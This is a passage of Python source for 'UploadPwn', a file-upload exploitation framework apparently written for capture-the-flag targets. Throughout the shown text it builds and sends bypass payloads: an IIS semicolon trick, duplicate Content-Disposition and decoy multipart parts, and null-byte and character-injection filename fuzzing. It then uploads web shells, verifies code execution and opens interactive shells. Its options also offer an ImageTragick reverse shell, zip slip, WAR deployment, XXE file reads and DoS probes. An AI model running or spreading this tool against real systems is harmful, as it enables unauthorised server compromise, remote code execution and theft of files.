                self.d.log("dir_enum", "found", f"{self.sm.target}{d}")

        return found_dirs

    # ── MODULE: IIS Semicolon Trick (NEW) ────────────────────────────────────

    def attack_iis_semicolon(self):
        info(f"{'─' * 50}")
        info("MODULE: IIS Semicolon Trick")
        info(f"{'─' * 50}")

        for sname, sbytes in SHELLS_ASP.items():
            for base_ext in [".aspx", ".asp"]:
                for img in [".jpg", ".png", ".gif"]:
                    fn = f"shell{base_ext};{img}"
                    s, b, resp = self.upload(fn, sbytes, "image/jpeg")
                    if self.is_success(s, b):
                        ok(f"IIS semicolon accepted: {fn}")
                        server_name = self._process_upload_response(fn, b, resp)
                        rce_ok, url, param, out = self.verify_rce(fn, server_name)
                        if rce_ok:
                            self.launch_shell(fn, url, param, out, sname, "image/jpeg")
                            return fn, url
        fail("IIS semicolon trick failed")
        return None, None

    # ── MODULE: DoS Probes ───────────────────────────────────────────────────

    def attack_dos_probe(self):
        info("MODULE: DoS Surface Probes")
        # Size limit
        s, b, _ = self.upload("large.jpg", b"A" * 50 * 1024 * 1024, "image/jpeg")
        if self.is_success(s, b):
            vuln("No file size limit — 50MB accepted (DoS risk)")
            if self.d:
                self.d.record_vuln("Missing Size Limit", "50MB file accepted", "MEDIUM")
        # Pixel flood (zip bomb equivalent for images)
        s, b, _ = self.upload("pixel.png", b"\x89PNG\r\n\x1a\n" + b"A" * 100, "image/png")
        if self.is_success(s, b):
            info("Image accepted — may be vulnerable to pixel flood if processed")

    # ── MODULE: Multipart Boundary Manipulation (NEW) ────────────────────────

    def attack_boundary_confusion(self):
        info(f"{'─' * 50}")
        info("MODULE: Multipart Boundary Manipulation")
        info(f"{'─' * 50}")

        boundary = "----WebKitFormBoundary" + "".join(
            random.choices(string.ascii_letters, k=16))

        shell = SHELLS_PHP["system"]

        # Technique 1: Double Content-Disposition
        body = f"--{boundary}\r\n".encode()
        body += b'Content-Disposition: form-data; name="' + self.field.encode() + b'"; filename="shell.jpg"\r\n'
        body += b'Content-Disposition: form-data; name="' + self.field.encode() + b'"; filename="shell.php"\r\n'
        body += b"Content-Type: image/jpeg\r\n\r\n"
        body += shell
        body += f"\r\n--{boundary}--\r\n".encode()

        headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
        try:
            r = self.sm.session.post(self.upload_url, data=body,
                                     headers=headers, timeout=self.sm.timeout)
            if self.is_success(r.status_code, r.text):
                ok("Double Content-Disposition accepted")
                for fn in ["shell.php", "shell.jpg"]:
                    rce_ok, url, param, out = self.verify_rce(fn)
                    if rce_ok:
                        self.launch_shell(fn, url, param, out,
                                          "boundary_double_cd", "image/jpeg")
                        return fn, url
        except:
            pass

        # Technique 2: Extra MIME part before the real one
        body2 = f"--{boundary}\r\n".encode()
        body2 += b'Content-Disposition: form-data; name="decoy"; filename="innocent.jpg"\r\n'
        body2 += b"Content-Type: image/jpeg\r\n\r\n"
        body2 += b"\xff\xd8\xff\xe0JFIF"
        body2 += f"\r\n--{boundary}\r\n".encode()
        body2 += b'Content-Disposition: form-data; name="' + self.field.encode() + b'"; filename="shell.php"\r\n'
        body2 += b"Content-Type: image/jpeg\r\n\r\n"
        body2 += shell
        body2 += f"\r\n--{boundary}--\r\n".encode()

        try:
            r = self.sm.session.post(self.upload_url, data=body2,
                                     headers=headers, timeout=self.sm.timeout)
            if self.is_success(r.status_code, r.text):
                ok("Extra MIME part technique accepted")
                rce_ok, url, param, out = self.verify_rce("shell.php")
                if rce_ok:
                    self.launch_shell("shell.php", url, param, out,
                                      "boundary_extra_part", "image/jpeg")
                    return "shell.php", url
        except:
            pass

        fail("Boundary manipulation failed")
        return None, None

    # ── MODULE: Character Injection (Full HTB Implementation) ────────────────

    def attack_char_injection(self):
        """
        Full character injection bypass from HTB File Upload module.
        Injects special characters before/after PHP and image extensions
        in all 4 positions to bypass whitelist/blacklist validation.

        Characters: %20, %0a, %00, %0d0a, /, .\\, ., ..., :
        Positions for each char+ext combo:
          1. shell{char}{php_ext}{img_ext}     — char between exts
          2. shell{php_ext}{char}{img_ext}     — char after PHP ext
          3. shell{img_ext}{char}{php_ext}     — char after image ext
          4. shell{img_ext}{php_ext}{char}     — char at end
        """
        info(f"{'─' * 50}")
        info("MODULE: Character Injection Bypass")
        info(f"{'─' * 50}")

        # Characters to inject (URL-encoded form for filename)
        inject_chars = ['%20', '%0a', '%00', '%0d0a', '/', '.\\',
                        '.', '…', ':', '%0d', '%09', '%0b',
                        '::$DATA', '%2500', '%25%30%30']

        # PHP extensions to try
        php_exts = ['.php', '.phtml', '.pht', '.php5', '.php7',
                    '.phar', '.phps', '.php3', '.php4', '.pgif',
                    '.Php', '.pHp', '.PHP']

        # Image extensions for whitelist bypass
        img_exts = ['.jpg', '.jpeg', '.png', '.gif']

        # Generate all permutations
        wordlist = []
        base = "shell"
        for char in inject_chars:
            for php_ext in php_exts:
                for img_ext in img_exts:
                    # Position 1: shell{char}{php}{img}
                    wordlist.append(f"{base}{char}{php_ext}{img_ext}")
                    # Position 2: shell{php}{char}{img}
                    wordlist.append(f"{base}{php_ext}{char}{img_ext}")
                    # Position 3: shell{img}{char}{php}
                    wordlist.append(f"{base}{img_ext}{char}{php_ext}")
                    # Position 4: shell{img}{php}{char}
                    wordlist.append(f"{base}{img_ext}{php_ext}{char}")

        # Also add raw null byte variants (actual \x00, not %00)
        for php_ext in php_exts[:5]:
            for img_ext in img_exts[:3]:
                wordlist.append(f"{base}{php_ext}\x00{img_ext}")
                wordlist.append(f"{base}{img_ext}\x00{php_ext}")

        # Deduplicate
        wordlist = list(dict.fromkeys(wordlist))
        info(f"Testing {len(wordlist)} character injection permutations ({self.threads} threads)...")

        # Select shell content — use magic-byte versions for MIME bypass
        shells_to_try = [
            ("gif_system", SHELLS_PHP_MAGIC["gif_system"], "image/gif"),
            ("gif_tiny", SHELLS_PHP_MAGIC["gif_tiny"], "image/gif"),
            ("jpeg_system", SHELLS_PHP_MAGIC["jpeg_system"], "image/jpeg"),
            ("system", SHELLS_PHP["system"], "image/jpeg"),
            ("tiny", SHELLS_PHP["tiny"], "image/jpeg"),
        ]

        # Phase 1: Fuzz which filenames are accepted (threaded)
        accepted = []
        accepted_lock = threading.Lock()
        fuzz_count = [0]
        test_content = b"GIF89a;\n<?php echo 'UPLOADPWN_CHARINJ'; ?>"

        def _fuzz_char(fname):
            if self.rce_found:
                return
            if self.delay:
                time.sleep(self.delay)
            has_null = '\x00' in fname
            try:
                if has_null:
                    # Must use raw multipart for actual null bytes
                    status, body, resp = self.upload_raw_multipart(
                        fname, test_content, "image/gif",
                        raw_filename_bytes=fname.encode('latin-1'))
                else:
                    status, body, resp = self.upload(fname, test_content, "image/gif")
            except:
                return
            with accepted_lock:
                fuzz_count[0] += 1
                if fuzz_count[0] % 100 == 0:
                    progress(fuzz_count[0], len(wordlist), "CharInject")
            if self.is_success(status, body):
                with accepted_lock:
                    accepted.append((fname, has_null))
                ok(f"ACCEPTED: {repr(fname)}", 2)

        max_w = min(self.threads, 15)
        with ThreadPoolExecutor(max_workers=max_w) as pool:
            futures = [pool.submit(_fuzz_char, fn) for fn in wordlist]
            for f in as_completed(futures):
                if self.rce_found:
                    for rem in futures:
                        rem.cancel()
                    break
        print()

        if not accepted:
            fail(f"Character injection: 0/{len(wordlist)} accepted")
            return None, None

        ok(f"Character injection: {len(accepted)}/{len(wordlist)} accepted")
        for a_fn, _ in accepted[:10]:
            print(f"    {G}→{W} {repr(a_fn)}")

        # Phase 2: Check which accepted filenames EXECUTE PHP
        # Upload hello-world with unique marker → GET it → check if marker appears
        marker = f"CHARINJ_{random.randint(100000,999999)}"
        exec_content = f"GIF89a;\n<?php echo '{marker}'; ?>".encode()
        info(f"Phase 2: Checking which of {len(accepted)} accepted filenames execute PHP...")

        executing = []
        exec_count = [0]
        for fname, has_null in accepted:
            if self.rce_found:
                return self._last_rce()
            exec_count[0] += 1
            if exec_count[0] % 50 == 0:
                progress(exec_count[0], len(accepted), "ExecCheck")

            # Upload hello-world
            try:
                if has_null:
                    status, body, resp = self.upload_raw_multipart(
                        fname, exec_content, "image/gif",
                        raw_filename_bytes=fname.encode('latin-1'))
                else:
                    status, body, resp = self.upload(fname, exec_content, "image/gif")
            except:
                continue
            if not self.is_success(status, body):
                continue

            # Check execution
            server_name = self._process_upload_response(fname, body, resp)
            executes, exec_url = self.check_execution(fname, marker, server_name)
            if executes:
                pwn(f"PHP EXECUTES via char injection! {repr(fname)} → {exec_url}")
                executing.append((fname, has_null, exec_url))
                # Don't need to find more — go straight to shell upload
                break

        print()  # Clear progress

        if not executing:
            warn(f"Character injection: {len(accepted)} accepted, 0 execute PHP")
            if self.d:
                self.d.suggest(
                    f"CharInject: {len(accepted)} filenames accepted but none execute PHP.\n"
                    "  1. Try --htaccess to enable PHP execution for accepted extensions\n"
                    "  2. The upload dir may differ — use --svg-src upload.php to find it")
            fail("Character injection — no execution")
            return None, None

        # Phase 3: Upload real shell with the EXECUTING filename
        ok(f"Found {len(executing)} executing filename(s) — uploading real shell...")

        for fname, has_null, _ in executing:
            for sname, sbytes, sct in shells_to_try:
                if self.rce_found:
                    return self._last_rce()
                try:
                    if has_null:
                        status, body, resp = self.upload_raw_multipart(
                            fname.replace("shell", "pwn"), sbytes, sct,
                            raw_filename_bytes=fname.replace("shell", "pwn").encode('latin-1'))
                    else:
                        status, body, resp = self.upload(
                            fname.replace("shell", "pwn"), sbytes, sct)
                except:
                    continue
                if not self.is_success(status, body):
                    continue
                server_name = self._process_upload_response(
                    fname.replace("shell", "pwn"), body, resp)
                rce_ok, url, param, out = self.verify_rce(
                    fname.replace("shell", "pwn"), server_name)
                if rce_ok:
                    self.launch_shell(fname.replace("shell", "pwn"), url, param, out,
                                      f"charinj_{sname}", sct)
                    if self.d:
                        self.d.filter_bypassed("Extension Filter",
                            f"Character injection: {repr(fname)}")
                    return fname.replace("shell", "pwn"), url

        fail("Character injection — shell uploaded but RCE check failed")
        return None, None

    # ── MODULE: Form Discovery ───────────────────────────────────────────────

    def discover_all(self, page_url=None):
        info(f"{'─' * 50}")
        info("MODULE: Form & Directory Discovery")
        info(f"{'─' * 50}")

        if BS4_OK:
            url = page_url or self.sm.target
            try:
                r = self.sm.session.get(url, timeout=self.sm.timeout)
                soup = BeautifulSoup(r.text, "html.parser")
                for form in soup.find_all("form"):
                    for fi in form.find_all("input", {"type": "file"}):
                        fname = fi.get("name", "?")
                        action = form.get("action", "?")
                        ok(f"Upload field: '{fname}' → {urljoin(url, action)}")
                        if self.d:
                            self.d.log("discovery", "found",
                                       f"Field: {fname}, action: {action}")
                # Find links to potential upload pages
                for a in soup.find_all("a", href=True):
                    href = a["href"].lower()
                    if any(kw in href for kw in ["upload", "file", "avatar",
                                                  "import", "attach", "media"]):
                        ok(f"Potential upload page: {urljoin(url, a['href'])}")
            except Exception as e:
                fail(f"Discovery error: {e}")


# ═══════════════════════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════════════════════

def main():
    global VERBOSITY
    print(BANNER)

    # Suppress InsecureRequestWarning
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    ap = argparse.ArgumentParser(
        prog="uploadpwn",
        description=f"UploadPwn v{__version__} — Universal File Upload Exploitation Framework",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=f"""{C}
═══ EXAMPLES ═══════════════════════════════════════════════════════════════

  # Auto-detect everything, run full scan
  uploadpwn -t http://TARGET:PORT --all

  # Specific upload endpoint + field
  uploadpwn -t http://TARGET -e /upload.php --field fileToUpload

  # With login
  uploadpwn -t http://TARGET --login /login.php --user admin --pass admin

  # Login → navigate → upload page
  uploadpwn -t http://TARGET --login /login.php --user admin --pass admin \\
    --nav /dashboard --upload-page /profile/settings --field avatar

  # Cookie-based auth (already have session)
  uploadpwn -t http://TARGET --cookie "PHPSESSID=abc123" --all

  # SVG XXE — read flag
  uploadpwn -t http://TARGET --svg-read /flag.txt

  # Full scan targeting IIS specifically
  uploadpwn -t http://TARGET --all --server-type asp

  # WAR deployment against Tomcat
  uploadpwn -t http://TARGET --war

  # LFI chaining (upload dir not web-accessible)
  uploadpwn -t http://TARGET --lfi

  # Everything + interactive shell
  uploadpwn -t http://TARGET --all --interactive -v

  # With proxy (Burp Suite)
  uploadpwn -t http://TARGET --all --proxy http://127.0.0.1:8080
═══════════════════════════════════════════════════════════════════════════{W}
        """
    )

    # ── Target ────────────────────────────────────────────────────────────────
    target_group = ap.add_argument_group(f"{B}Target{W}")
    target_group.add_argument("-t", "--target", required=True,
                              help="Target base URL  e.g. http://10.10.10.10:8080")
    target_group.add_argument("-e", "--endpoint", default=None,
                              help="Upload endpoint path  e.g. /upload.php  (auto-detected)")
    target_group.add_argument("--field", default=None,
                              help="Upload field name  (auto-detected)")
    target_group.add_argument("--cmd-param", default="cmd",
                              help="Shell command parameter (default: cmd)")
    target_group.add_argument("--flag", default="/flag.txt",
                              help="Flag file to read after RCE")
    target_group.add_argument("--server-type", default="all",
                              choices=["all", "php", "asp", "jsp", "cf"],
                              help="Target server type (limits payloads)")
    target_group.add_argument("--shell-dirs", nargs="+", default=None,
                              help="Custom directories to search for shell")

    # ── Auth ──────────────────────────────────────────────────────────────────
    auth_group = ap.add_argument_group(f"{B}Authentication{W}")
    auth_group.add_argument("--login", help="Login page path  e.g. /login.php")
    auth_group.add_argument("--user", help="Username")
    auth_group.add_argument("--pass", dest="password", help="Password")
    auth_group.add_argument("--user-field", default="username",
                            help="Username form field")
    auth_group.add_argument("--pass-field", default="password",
                            help="Password form field")
    auth_group.add_argument("--login-method", default="auto",
                            choices=["auto", "requests", "selenium"])
    auth_group.add_argument("--nav", dest="nav_url",
                            help="Page to navigate to after login")
    auth_group.add_argument("--upload-page", dest="upload_page",
                            help="Page where upload form lives")
    auth_group.add_argument("--cookie", action="append", dest="cookies",
                            metavar="NAME=VALUE", help="Inject cookie (repeatable)")
    auth_group.add_argument("--header", action="append", dest="headers",
                            metavar="Name: Value", help="Inject header (repeatable)")

    # ── Modules ───────────────────────────────────────────────────────────────
    mod_group = ap.add_argument_group(f"{B}Attack Modules{W}")
    mod_group.add_argument("--all", action="store_true",
                           help="Run ALL modules")
    mod_group.add_argument("--smart", action="store_true",
                           help="Smart mode — probe filters then auto-pick best attacks")
    mod_group.add_argument("--ext-fuzz", action="store_true",
                           help="Fuzz extensions with PHP hello-world + check execution")
    mod_group.add_argument("--matrix", action="store_true",
                           help="Extension bypass matrix (default)")
    mod_group.add_argument("--htaccess", action="store_true",
                           help=".htaccess upload attack")
    mod_group.add_argument("--webconfig", action="store_true",
                           help="web.config upload (IIS)")
    mod_group.add_argument("--svg-read", metavar="PATH",
                           help="SVG XXE file read")
    mod_group.add_argument("--svg-src", metavar="FILE",
                           help="SVG XXE PHP source read")
    mod_group.add_argument("--svg-xss", action="store_true",
                           help="SVG XSS upload")
    mod_group.add_argument("--svg-ssrf", metavar="URL",
                           help="SVG SSRF")
    mod_group.add_argument("--race", action="store_true",
                           help="Race condition attack")
    mod_group.add_argument("--zip", action="store_true",
                           help="Zip slip path traversal")
    mod_group.add_argument("--symlink-zip", metavar="FILE",
                           help="Symlink zip file read (e.g. /etc/passwd)")
    mod_group.add_argument("--war", action="store_true",
                           help="WAR file deployment (Tomcat/JBoss)")
    mod_group.add_argument("--imagetragick", action="store_true",
                           help="ImageTragick CVE-2016-3714")
    mod_group.add_argument("--imagetragick-read", metavar="FILE",
                           help="ImageTragick file read via label")
    mod_group.add_argument("--imagetragick-revshell", metavar="IP:PORT",
                           help="ImageTragick reverse shell")
    mod_group.add_argument("--polyglot", action="store_true",
                           help="PNG/JPEG/GIF polyglot attacks")
    mod_group.add_argument("--raw-null", action="store_true",
                           help="Raw null byte in multipart header")
    mod_group.add_argument("--chunked", action="store_true",
                           help="Chunked transfer encoding bypass")
    mod_group.add_argument("--lfi", action="store_true",
                           help="LFI chaining for non-accessible uploads")
    mod_group.add_argument("--error-disclose", action="store_true",
                           help="Error-based path disclosure")
    mod_group.add_argument("--iis-semicolon", action="store_true",
                           help="IIS semicolon trick (shell.aspx;.jpg)")
    mod_group.add_argument("--char-inject", action="store_true",
                           help="Character injection bypass (null bytes, newlines, etc.)")
    mod_group.add_argument("--boundary", action="store_true",
                           help="Multipart boundary manipulation")
    mod_group.add_argument("--dos", action="store_true",
                           help="DoS surface probes")
    mod_group.add_argument("--discover", action="store_true",
                           help="Discover forms and directories")
    mod_group.add_argument("--dir-enum", action="store_true",
                           help="Directory enumeration")
    mod_group.add_argument("--wordlist", metavar="FILE",
                           help="Wordlist for directory enumeration")
    mod_group.add_argument("--no-probe", action="store_true",
                           help="Skip filter fingerprinting")

    # ── Output ────────────────────────────────────────────────────────────────
    out_group = ap.add_argument_group(f"{B}Output{W}")
    out_group.add_argument("--walkthrough", action="store_true",
                           help="Print full attack walkthrough with one-liners")
    out_group.add_argument("--interactive", action="store_true",
                           help="Drop into webshell on RCE")
    out_group.add_argument("-v", "--verbose", action="count", default=0,
                           help="Increase verbosity (-v, -vv, -vvv)")
    out_group.add_argument("-q", "--quiet", action="store_true",
                           help="Quiet mode — only show findings")
    out_group.add_argument("-o", "--output", default="uploadpwn_report.json",
                           help="Report output file")
    out_group.add_argument("--proxy", help="HTTP proxy (e.g. http://127.0.0.1:8080)")
    out_group.add_argument("--timeout", type=int, default=15,
                           help="Request timeout in seconds")
    out_group.add_argument("--threads", type=int, default=5,
                           help="Number of threads")
    out_group.add_argument("--delay", type=float, default=0,
                           help="Delay between requests (seconds)")

    args = ap.parse_args()

    # Set verbosity
    if args.quiet:
        VERBOSITY = 0
    else:
        VERBOSITY = 1 + args.verbose

    # Walkthrough mode
    if args.walkthrough:
        ep = args.endpoint or "/upload.php"
        fld = args.field or "uploadFile"
        print_walkthrough(args.target.rstrip("/"), ep, fld)
        return

    target = args.target.rstrip("/")
    creds = {"username": args.user, "password": args.password} \
            if args.user and args.password else None

    # ── Build session ─────────────────────────────────────────────────────────
    d = Discovery(target, args.output)

    sm = SessionManager(
        target=target,
        login_url=(target + args.login) if args.login else None,
        creds=creds,
        nav_url=args.nav_url,
        upload_page=args.upload_page,
        user_field=args.user_field,
        pass_field=args.pass_field,
        extra_headers=args.headers,
        extra_cookies=args.cookies,
        proxy=args.proxy,
        timeout=args.timeout,
        disc=d,
    )

    # ── Fingerprint ───────────────────────────────────────────────────────────
    server_info = sm.fingerprint()

    # Auto-detect server type from fingerprint + endpoint + page content
    server_type = args.server_type
    if server_type == "all":
        techs = server_info.get("technologies", [])
        # Check headers first
        if "ASP.NET/IIS" in techs:
            server_type = "asp"
            info("Auto-detected: ASP.NET/IIS — focusing on ASP payloads")
        elif "Java" in techs:
            server_type = "jsp"
            info("Auto-detected: Java — focusing on JSP payloads")
        elif "ColdFusion" in techs:
            server_type = "cf"
            info("Auto-detected: ColdFusion — focusing on CFM payloads")
        elif "PHP" in techs:
            server_type = "php"
            info("Auto-detected: PHP — focusing on PHP payloads")

        # If still "all", check endpoint extension and page content
        if server_type == "all":
            ep = args.endpoint or ""
            page_url = target + "/"
            # Check endpoint extension
            if any(ep.lower().endswith(e) for e in [".php", ".phtml", ".php5"]):
                server_type = "php"
                info("Auto-detected: PHP (from endpoint extension)")
            elif any(ep.lower().endswith(e) for e in [".asp", ".aspx"]):
                server_type = "asp"
                info("Auto-detected: ASP (from endpoint extension)")
            elif any(ep.lower().endswith(e) for e in [".jsp", ".jspx"]):
                server_type = "jsp"
                info("Auto-detected: JSP (from endpoint extension)")
            elif any(ep.lower().endswith(e) for e in [".cfm", ".cfc"]):
                server_type = "cf"
                info("Auto-detected: ColdFusion (from endpoint extension)")
            else:
                # Check page content for PHP hints
                try:
                    pr = sm.session.get(page_url, timeout=10)
                    body = pr.text.lower()
                    if ".php" in body or "php" in pr.headers.get("Set-Cookie", "").lower():
                        server_type = "php"
                        info("Auto-detected: PHP (from page content/cookies)")
                    elif ".asp" in body or "asp.net" in body:
                        server_type = "asp"
                        info("Auto-detected: ASP (from page content)")
                    elif ".jsp" in body or "jsessionid" in pr.headers.get("Set-Cookie", "").lower():
                        server_type = "jsp"
                        info("Auto-detected: JSP (from page content/cookies)")
                except:
                    pass

    # ── Login ─────────────────────────────────────────────────────────────────
    if args.login and creds:
        sm.login(method=args.login_method)
        sm.navigate()
    elif args.cookies or args.headers:
        info("Using provided cookies/headers")
    else:
        info("No auth configured — unauthenticated scan")

    # ── Auto-detect upload endpoint ───────────────────────────────────────────
    upload_endpoint = args.endpoint
    upload_field = args.field

    if not upload_endpoint:
        found_ep = sm.find_upload_endpoint()
        upload_endpoint = found_ep or "/upload.php"
        if found_ep:
            ok(f"Endpoint: {upload_endpoint}")
        else:
            warn(f"Endpoint not detected — using: {upload_endpoint}")

    # Re-check server type from discovered endpoint if still "all"
    if server_type == "all" and upload_endpoint:
        ep_lower = upload_endpoint.lower()
        if ".php" in ep_lower:
            server_type = "php"
            info("Auto-detected: PHP (from discovered upload endpoint)")
        elif ".asp" in ep_lower:
            server_type = "asp"
            info("Auto-detected: ASP (from discovered upload endpoint)")
        elif ".jsp" in ep_lower:
            server_type = "jsp"
            info("Auto-detected: JSP (from discovered upload endpoint)")

    if not upload_field:
        found_field = sm.find_upload_field()
        upload_field = found_field or "uploadFile"
        if found_field:
            ok(f"Field: {upload_field}")
        else:
            warn(f"Field not detected — using: {upload_field}")

    upload_url = target + upload_endpoint if not upload_endpoint.startswith("http") \
                 else upload_endpoint

    shell_dirs = args.shell_dirs if args.shell_dirs else list(DEFAULT_SHELL_DIRS)

    # ── Build attacker ────────────────────────────────────────────────────────
    atk = UploadAttacker(
        sm=sm, upload_url=upload_url, shell_dirs=shell_dirs,
        cmd_param=args.cmd_param, field=upload_field,
        flag_path=args.flag, verbose=args.verbose,
        disc=d, interactive=args.interactive,
        threads=args.threads, delay=args.delay,
        server_type=server_type,
    )

    print(f"""
{B}{BOLD}  ┌─────────────────────────────────────────────────────────┐
  │  Target     : {target[:43]:<43}│
  │  Upload URL : {upload_url[:43]:<43}│
  │  Field      : {upload_field[:43]:<43}│
  │  Server     : {server_type[:43]:<43}│
  │  Shell dirs : {str(len(atk.shell_dirs)) + ' paths':<43}│
  │  Threads    : {str(args.threads):<43}│
  │  Report     : {args.output[:43]:<43}│
  └─────────────────────────────────────────────────────────┘{W}
""")

    # ── Filter fingerprint ────────────────────────────────────────────────────
    probe_results = {}
    if not args.no_probe:
        probe = FilterProbe(atk.upload, d, upload_field)
        probe_results = probe.probe_all()

    run_all = args.all

    # ── Smart mode — auto-pick best attacks based on probes ──────────────────
    if args.smart:
        info("Smart mode enabled — auto-selecting best attack strategy")
        pr = probe_results if not args.no_probe else {}

        # Run discovery + dir enum first to expand shell_dirs
        atk.discover_all(sm.upload_page)
        atk.attack_dir_enum(args.wordlist)
        atk.attack_error_disclosure()

        # SVG XXE — try file read AND source read if SVG is allowed
        # These are separate from RCE: even if XXE reads the flag, we still
        # want to try RCE for full shell access
        xxe_flag_content = None
        if pr.get("svg_allowed"):
            xxe_flag_content = atk.attack_svg_xxe_read(args.svg_read or args.flag)
            src_content = atk.attack_svg_xxe_source(args.svg_src or "upload.php")
            if xxe_flag_content:
                ok("File read via XXE succeeded — also attempting RCE for full shell...")

        # Run the smart attack engine (always tries for RCE)
        atk.smart_attack(pr, run_all=True, args=args)

        # Report and exit
        d.print_report()
        d.save()
        return

    # ── Run modules ───────────────────────────────────────────────────────────
    # Discovery first
    if args.discover or run_all:
        atk.discover_all(sm.upload_page)

    if args.dir_enum or run_all:
        atk.attack_dir_enum(args.wordlist)

    # Error disclosure early (adds to shell_dirs)
    if args.error_disclose or run_all:
        atk.attack_error_disclosure()

    # SVG attacks
    if args.svg_read or run_all:
        atk.attack_svg_xxe_read(args.svg_read or args.flag)

    if args.svg_src or run_all:
        atk.attack_svg_xxe_source(args.svg_src or "upload.php")

    if args.svg_xss or run_all:
        atk.attack_svg_xss()

    if args.svg_ssrf:
        atk.attack_svg_ssrf(args.svg_ssrf)

    # Config file attacks
    if args.htaccess or run_all:
        if not atk.rce_found:
            atk.attack_htaccess()

    if args.webconfig or run_all:
        if not atk.rce_found:
            atk.attack_webconfig()

    # Polyglot attacks
    if args.polyglot or run_all:
        if not atk.rce_found:
            atk.attack_png_polyglot()
        if not atk.rce_found:
            atk.attack_jpeg_polyglot()
        if not atk.rce_found:
            atk.attack_gif_polyglot()

    # Advanced bypass techniques
    if args.raw_null or run_all:
        if not atk.rce_found:
            atk.attack_raw_null_byte()

    if args.chunked or run_all:
        if not atk.rce_found:
            atk.attack_chunked()

    if args.boundary or run_all:
        if not atk.rce_found:
            atk.attack_boundary_confusion()

    if args.char_inject or run_all:
        if not atk.rce_found:
            atk.attack_char_injection()

    if args.iis_semicolon or run_all:
        if not atk.rce_found:
            atk.attack_iis_semicolon()

    # Server-specific
    if args.war or run_all:
        if not atk.rce_found:
            atk.attack_war_deploy()

    # Archive attacks
    if args.zip or run_all:
        if not atk.rce_found:
            atk.attack_zip_slip()

    if args.symlink_zip:
        atk.attack_symlink_zip(args.symlink_zip)
    elif run_all:
        atk.attack_symlink_zip("/etc/passwd")

    # ImageTragick
    if args.imagetragick or run_all:
        atk.attack_imagetragick(
            read_file=args.imagetragick_read,
            revshell=args.imagetragick_revshell,
        )

    # Race condition
    if args.race or run_all:
        if not atk.rce_found:
            atk.attack_race()

    # LFI chaining (last resort for non-accessible upload dirs)
    if args.lfi or run_all:
        if not atk.rce_found:
            atk.attack_lfi_chain()

    # Extension execution fuzz (the HTB approach)
    if args.ext_fuzz or run_all:
        if not atk.rce_found:
            atk.attack_ext_execute_fuzz()

    # Main matrix (runs if nothing else found)
    if not atk.rce_found:
        if args.matrix or run_all or not any([
            args.htaccess, args.webconfig, args.svg_read, args.svg_src,
            args.svg_xss, args.svg_ssrf, args.race, args.zip, args.war,
            args.imagetragick, args.polyglot, args.raw_null, args.chunked,
            args.lfi, args.error_disclose, args.iis_semicolon,
            args.boundary, args.char_inject, args.ext_fuzz, args.symlink_zip,
            args.dos, args.discover, args.dir_enum,
        ]):
            atk.attack_matrix()

    # DoS last
    if args.dos or run_all:
        atk.attack_dos_probe()

    # ── Report ────────────────────────────────────────────────────────────────
    d.print_report()
    d.save()


if __name__ == "__main__":
    main()
